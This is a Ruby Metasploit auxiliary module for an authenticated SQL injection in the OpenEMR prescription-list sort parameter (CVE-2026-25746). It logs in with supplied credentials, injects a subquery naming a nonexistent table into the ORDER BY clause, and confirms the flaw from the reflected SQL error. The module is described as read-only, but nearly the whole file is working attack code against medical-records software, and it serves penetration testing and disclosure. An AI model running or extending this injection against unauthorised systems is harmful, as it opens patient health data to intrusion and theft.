##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Authenticated SQL Injection in Prescription List Sort',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in OpenEMR prior to 8.0.0.
          C_Prescription::list_action (Prescription::prescriptions_factory)
          concatenates the GET 'sort' parameter into an ORDER BY clause without
          sanitization, reachable at
          /controller.php?prescription=&list=&id=<pid>&sort=<inj>. An
          authenticated user holding the patients/rx ACL can inject SQL
          (error/boolean/time based). This module confirms the flaw read-only
          by injecting a reference to a non-existent table and detecting the
          reflected SQL error in the response.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25746']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID', [true, 'Patient ID to target for the prescription list', 1])
      ]
    )
  end

  MARKER = 'amndr_no_such_tbl_x7'.freeze

  # Merge freshly returned Set-Cookie values into an accumulated cookie string.
  def merge_cookies(current, res)
    new = res.respond_to?(:get_cookies) ? res.get_cookies.to_s : ''
    return current if new.empty?

    jar = {}
    "#{current};#{new}".split(';').each do |pair|
      k, v = pair.strip.split('=', 2)
      next if k.nil? || k.empty?

      jar[k] = v
    end
    jar.map { |k, v| v.nil? ? k : "#{k}=#{v}" }.join('; ')
  end

  def login
    cookies = ''

    # Phase 1: seed a PHP session by hitting the login screen. Some deployments
    # do not set a cookie here; that is fine, the login POST will set one.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    cookies = merge_cookies(cookies, res) if res

    # Phase 2: submit the login credentials.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies.empty? ? nil : cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    fail_with(Failure::Unreachable, 'No response from login POST') unless res

    # Transport-OK only for 200/301/302/303. Detect failure by redirect/body content.
    unless [200, 301, 302, 303].include?(res.code)
      fail_with(Failure::NoAccess, "Login POST returned unexpected HTTP #{res.code}")
    end

    location = res.headers['Location'].to_s

    if location =~ /login_screen\.php/ || location =~ /error=1/ ||
       res.body.to_s =~ /login_screen\.php/ || res.body.to_s =~ /error=1/
      fail_with(Failure::NoAccess, 'Authentication failed (bad credentials or site)')
    end

    # Session id rotates after a successful login POST.
    cookies = merge_cookies(cookies, res)

    # Two-phase login (OpenEMR 7.0.3+): finalize by following the main.php
    # redirect when present. Older/differently-configured targets may not issue
    # a token_main redirect, so treat it as best-effort.
    unless location.empty?
      final_uri =
        if location =~ %r{^https?://}i
          URI(location).request_uri
        elsif location.start_with?('/')
          location
        else
          normalize_uri(target_uri.path, 'interface', 'main', location)
        end

      res = send_request_cgi(
        'method' => 'GET',
        'uri' => final_uri,
        'cookie' => cookies.empty? ? nil : cookies
      )
      cookies = merge_cookies(cookies, res) if res
    end

    fail_with(Failure::NoAccess, 'No session cookie obtained after login') if cookies.empty?

    cookies
  end

  def run
    cookies = login
    print_good('Authenticated to OpenEMR; session finalized')

    payload = "(SELECT 1 FROM #{MARKER})"

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'controller.php'),
      'cookie' => cookies,
      'vars_get' => {
        'prescription' => '',
        'list' => '',
        'id' => datastore['PID'].to_s,
        'sort' => payload,
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response to the injection request')
      return
    end

    body = res.body.to_s

    if body =~ /login_screen\.php/ || body =~ /session timeout/i
      print_error('Request hit a session error page, not the vulnerable endpoint')
      return
    end

    unless body.include?('SQL Statement failed') && body.include?(MARKER)
      print_error('Confirm pattern not observed; target does not appear vulnerable')
      return
    end

    print_good('SQL injection confirmed: reflected SQL error references injected table name')

    evidence_line = body.each_line.find { |l| l.include?(MARKER) } || 'SQL Statement failed'
    print_good("Evidence: #{evidence_line.strip[0, 300]}")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Authenticated SQLi (Prescription sort)',
      refs: references,
      info: "Reflected SQL error referencing injected table #{MARKER}"
    )
  end
end
